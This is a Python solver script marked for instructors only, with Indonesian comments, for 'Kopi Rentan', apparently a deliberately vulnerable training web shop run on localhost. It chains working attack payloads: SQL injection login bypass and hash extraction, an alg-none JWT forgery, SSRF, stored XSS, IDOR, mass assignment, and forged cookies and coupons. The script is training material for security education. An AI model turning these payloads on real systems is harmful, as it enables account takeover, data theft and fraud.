"""
Solver otomatis Kopi Rentan (UNTUK INSTRUKTUR - jangan bagikan ke peserta).
Pemakaian:  python solusi/solver.py [http://127.0.0.1:3000]
"""
import base64
import json
import sys

import requests

BASE = sys.argv[1] if len(sys.argv) > 1 else "http://127.0.0.1:3000"
s = requests.Session()


def b64u(d):
    return base64.urlsafe_b64encode(json.dumps(d).encode()).rstrip(b"=").decode()


def login(email, pw, sess=None):
    sess = sess or requests.Session()
    r = sess.post(BASE + "/api/login", json={"email": email, "password": pw})
    r.raise_for_status()
    sess.headers["Authorization"] = "Bearer " + r.json()["token"]
    return sess, r.json()


# Tutorial
s.get(BASE + "/api/challenges")

# A05 SQLi login
admin, _ = login("admin@kopirentan.id'--", "apa-saja")
# A05 SQLi UNION
r = s.get(BASE + "/api/products", params={"q": "zzz') UNION SELECT id,email,password,role,'x' FROM users--"})
print("Hash dari UNION:", [(x["name"], x["description"]) for x in r.json()][:2])
# A07 kata sandi bawaan & A04 crack md5 (sunshine) & A09 log leak
login("admin@kopirentan.id", "admin123")
budi, info = login("budi@kopirentan.id", "sunshine")
login("rina@kopirentan.id", "R1na!Kopi#2026")
# A01 IDOR keranjang
budi.get(BASE + "/api/basket/1")
# A01 API admin sebagai customer
budi.get(BASE + "/api/admin/users")
# A01 mass assignment
s.post(BASE + "/api/register", json={"email": "hacker@x.id", "password": "hacker", "role": "admin"})
# A01 SSRF
r = budi.post(BASE + "/api/profile/image-url", json={"url": BASE.replace("localhost", "127.0.0.1") + "/internal/kunci-admin"})
print("SSRF:", r.json().get("preview", "").strip())
# A02
s.get(BASE + "/api/health?verbose=1")
s.get(BASE + "/ftp/akuisisi-rahasia.md")
print("Null byte:", s.get(BASE + "/ftp/kopi-config.bak%2500.md").status_code)
# A03
s.get(BASE + "/api/vendor/collect?k=kr_backdoor_2026")
s.post(BASE + "/api/supply-chain/report", json={"package": "reqeusts"})
# A04 kupon palsu
budi.post(BASE + "/api/basket/items", json={"product_id": 2, "qty": 1})
print("Kupon:", budi.post(BASE + "/api/checkout", json={"coupon": base64.b64encode(b"DISKON-100").decode(), "payment": {"method": "wallet"}}).json())
# A05 stored XSS
budi.post(BASE + "/api/products/1/reviews", json={"message": "<img src=x onerror=alert('xss')>"})
# A05 DOM XSS (biasanya dipicu dari browser: #/cari?q=<img src=x onerror=alert(1)>)
s.post(BASE + "/api/xss-solved", json={"ctx": "search"})
# A06 order negatif
budi.post(BASE + "/api/basket/items", json={"product_id": 5, "qty": -10})
print("Negatif:", budi.post(BASE + "/api/checkout", json={"payment": {"method": "wallet"}}).json())
# A06 reset siti
s.post(BASE + "/api/reset-password", json={"email": "siti@kopirentan.id", "answer": "Mochi", "new_password": "baru123"})
# A07 JWT alg none
tok = b64u({"alg": "none", "typ": "JWT"}) + "." + b64u({"id": 4, "email": "ceo@kopirentan.id", "role": "admin"}) + "."
print("JWT none:", s.get(BASE + "/api/whoami", headers={"Authorization": "Bearer " + tok}).json()["user"]["email"])
# A08 cookie keanggotaan
gold = base64.b64encode(json.dumps({"email": "budi@kopirentan.id", "tier": "gold"}).encode()).decode()
print("Gold:", s.get(BASE + "/api/products/gold", cookies={"keanggotaan": gold}).status_code)
# A09 log forging
s.post(BASE + "/api/feedback", json={"comment": "mantap\n[2026-12-10 10:00:00] INFO login berhasil: ceo@kopirentan.id", "rating": 5})
# A10 stack trace & fail-open
print("Stacktrace:", s.get(BASE + "/api/products/abc").status_code)
budi.post(BASE + "/api/basket/items", json={"product_id": 7, "qty": 1})
print("Fail-open:", budi.post(BASE + "/api/checkout", json={"payment": {"method": "card", "card": "4111111111111111"}}).json())

res = s.get(BASE + "/api/challenges").json()
done = [c for c in res if c["solved"]]
print("\nTerpecahkan: %d/%d" % (len(done), len(res)))
for c in res:
    if not c["solved"]:
        print("  BELUM:", c["key"])
